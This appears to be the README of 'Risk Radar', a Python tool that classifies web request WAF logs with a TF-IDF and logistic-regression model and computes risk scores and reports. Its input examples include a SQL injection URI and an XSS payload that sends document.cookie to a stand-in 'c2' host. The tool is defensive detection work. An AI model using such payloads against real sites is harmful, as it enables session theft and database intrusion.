# Risk Radar

Risk Radar is a Python application that analyzes web request WAF logs, identifies likely
attack payloads in each request URI, calculates a risk score, and generates:

- `output/requests_enriched.csv`: all requests sorted by descending risk score, with the
  predicted attack type and model confidence.
- `output/risk_by_ip.csv`: aggregate maximum, average, and request counts by source IP.
- `output/attack_report.html`: HTML report with statistics,
  filtering, sorting, pagination, and CSV export controls.

The included dataset contains 61 requests from 27 unique IP addresses. Running the project
trains the classifier from the bundled corpus and processes `input/requests.csv`.

## Project structure

```text
Risk_Radar/
|-- algorithm.py                  Main training, classification, scoring, CSV, and HTML logic
|-- readme.md                     Project documentation
|-- requirements.txt              Pinned Python dependencies
|-- corpus/
|   `-- attack_corpus.csv         Labeled payload examples used to train the classifier
|-- input/
|   `-- requests.csv              Web request log to analyze
`-- output/
    |-- requests_enriched.csv     Generated detailed request results
    |-- risk_by_ip.csv            Generated results grouped by IP
    `-- attack_report.html        Generated interactive HTML report
```



## How the classifier works

1. **Corpus loading**
   - `corpus/attack_corpus.csv` is read line by line.
   - Each row supplies a payload, an attack type, and a base severity.
   - Payload text is converted to lowercase and repeated whitespace is collapsed.

2. **Text representation**
   - A character-level `TfidfVectorizer` extracts character n-grams with lengths from 2 to
     5 characters.
   - Character n-grams allow the model to recognize attack patterns even when payloads use
     URL encoding, punctuation, fragments, or minor variations.
   - `min_df=1` retains every n-gram found in the training corpus.

3. **Classification**
   - `LabelEncoder` converts attack-type names into numeric classes.
   - A multinomial `LogisticRegression` classifier is trained on the TF-IDF vectors.
   - For each `uri` in the input log, the model predicts a class and supplies
     `predict_proba` values for all classes.
   - `model_confidence` is the highest probability returned by the model.

The bundled corpus includes benign traffic and examples for classes such as SQL injection,
XSS, RCE, LFI, SSRF, SSTI, security misconfiguration, scanners, and credential stuffing.


## Risk score calculation

For each predicted request, the script calculates:

```text
base severity
x attack-type multiplier
x payload complexity
x IP repetition factor
x confidence factor
```

The result is multiplied by 100 and capped at 100:

```text
risk_score = round(min(calculated_risk * 100, 100), 2)
```

The components are:

- **Base severity:** imported from `corpus/attack_corpus.csv` for the predicted attack type.
- **Attack multiplier:** RCE `1.3`, advanced XSS `1.1`, LFI `1.15`, and security
  misconfiguration `0.8`. Other types use `1.0`.
- **Payload complexity:** starts at `1.0`, with increases for URL-encoded sequences,
  shell operators, command-download tools or URLs, and payloads longer than 300 characters.
- **IP repetition:** adds `0.15` when an IP appears more than 10 times and `0.30` when it
  appears more than 50 times.
- **Confidence:** is mapped to `0.6 + (0.4 * model_confidence)`, so low-confidence
  predictions reduce the score.
- **Benign override:** if a request is classified as benign with confidence greater than
  `0.7`, its risk score is `0.0`.

Risk classes in the HTML report are:

| Score | Risk class |
|---:|---|
| 75.01-100 | High |
| 50.01-75 | Medium |
| 25.01-50 | Low |
| 10.01-25 | Very low |
| 0-10 | None |

## Requirements

- Windows, Linux, or macOS
- Python 3
- Internet access only when installing Python packages

The pinned dependencies are:

| Package | Pinned version |
|---|---:|
| numpy | 2.4.2 |
| pandas | 3.0.0 |
| scikit-learn | 1.8.0 |
| tabulate | 0.9.0 |

## Windows setup

Open PowerShell in the project folder.

### 1. Confirm Python

```powershell
python --version
```

Use a 64-bit Python installation. The project was verified with Python 3.13.1.

### 2. Create and activate a virtual environment

```powershell
python -m venv .venv
.\.venv\Scripts\Activate.ps1
```

If PowerShell prevents activation, temporarily allow local scripts for the current process:

```powershell
Set-ExecutionPolicy -Scope Process -ExecutionPolicy Bypass
.\.venv\Scripts\Activate.ps1
```

To deactivate the environment later:

```powershell
deactivate
```

### 3. Upgrade pip and install dependencies

```powershell
python -m pip install --upgrade pip
python -m pip install -r requirements.txt
```

## macOS or Linux setup

```bash
python3 -m venv .venv
source .venv/bin/activate
python -m pip install --upgrade pip
python -m pip install -r requirements.txt
```

## Preparing the input

Place the log you want to analyze at `input/requests.csv`. The script currently requires an
`ip` column and a `uri` column.

```csv
timestamp,ip,method,uri,status,user_agent
2026-02-01T10:00:01Z,192.168.1.10,GET,/index.php?id=1,200,Mozilla/5.0
2026-02-01T10:01:10Z,45.9.1.2,GET,/index.php?id=1%20OR%201=1--,200,curl/7.68.0
```

The columns `timestamp`, `method`, `status`, and `user_agent` are optional for processing,
but `ip` and `uri` must exist.

Keep the file valid CSV. If a URI contains commas or quotes, quote the field:

```csv
"<script>new Image().src='http://c2?'+document.cookie</script>"
```

To add training examples, append rows to `corpus/attack_corpus.csv` using:

```csv
payload,attack_type,base_severity
your-payload-here,new_attack_type,0.6
```

Payloads containing commas must be quoted correctly. `base_severity` should be a number
between `0.0` and `1.0`. Retraining happens automatically the next time `algorithm.py` runs.
There is no persisted model file: the TF-IDF vectorizer and logistic regression model are
re-created and fitted at startup.

## Running the project

From the project root, with the virtual environment activated:

```powershell
python algorithm.py
```

On macOS or Linux:

```bash
python algorithm.py
```

The script will:

1. Load and normalize `corpus/attack_corpus.csv`.
2. Train the TF-IDF and logistic-regression pipeline.
3. Read `ip` and `uri` from `input/requests.csv`.
4. Classify each URI and calculate risk.
5. Sort the requests by descending risk.
6. Write three files under `output`.

At successful completion, the terminal prints the locations of the generated CSV and HTML
reports.

## Reviewing results

Open `output/attack_report.html` in a browser. It provides:

- Total requests and unique-IP statistics
- Requests per predicted attack type
- The five highest-risk IPs
- Top suspicious requests
- A risk-colored table
- Text and attack-type filtering
- Risk score comparisons
- Pagination and sortable columns
- CSV export of the currently visible/filtered rows

Open `output/requests_enriched.csv` to inspect every request. Its key columns are:

- `ip`: source IP address
- `uri`: original request URI
- `payload`: lowercase, whitespace-normalized copy of the URI
- `attack_type`: predicted corpus class
- `model_confidence`: highest model probability
- `risk_score`: calculated score from 0 to 100

Open `output/risk_by_ip.csv` for:

- `max_risk`: highest request risk for the IP
- `avg_risk`: average request risk for the IP
- `count_requests`: number of requests used in the aggregation

## Troubleshooting

### `ModuleNotFoundError`

Make sure the virtual environment is activated and install the pinned dependencies:

```powershell
python -m pip install -r requirements.txt
```

### Missing input or output

Run the script from the project root. The script expects these relative paths:

- `corpus/attack_corpus.csv`
- `input/requests.csv`
- `output/` (it must exist before the script runs)

Create the folder if necessary:

```powershell
New-Item -ItemType Directory -Force output
```

### Incorrect CSV parsing

Verify that `input/requests.csv` has the header `ip,uri` and that comma-containing fields
are enclosed in double quotes. UTF-8 encoding is recommended.

### Corpus errors

Each corpus row must provide a payload, attack type, and numeric base severity. Blank lines
and the header line are ignored. Keep payloads and attack types free of leading or trailing
whitespace.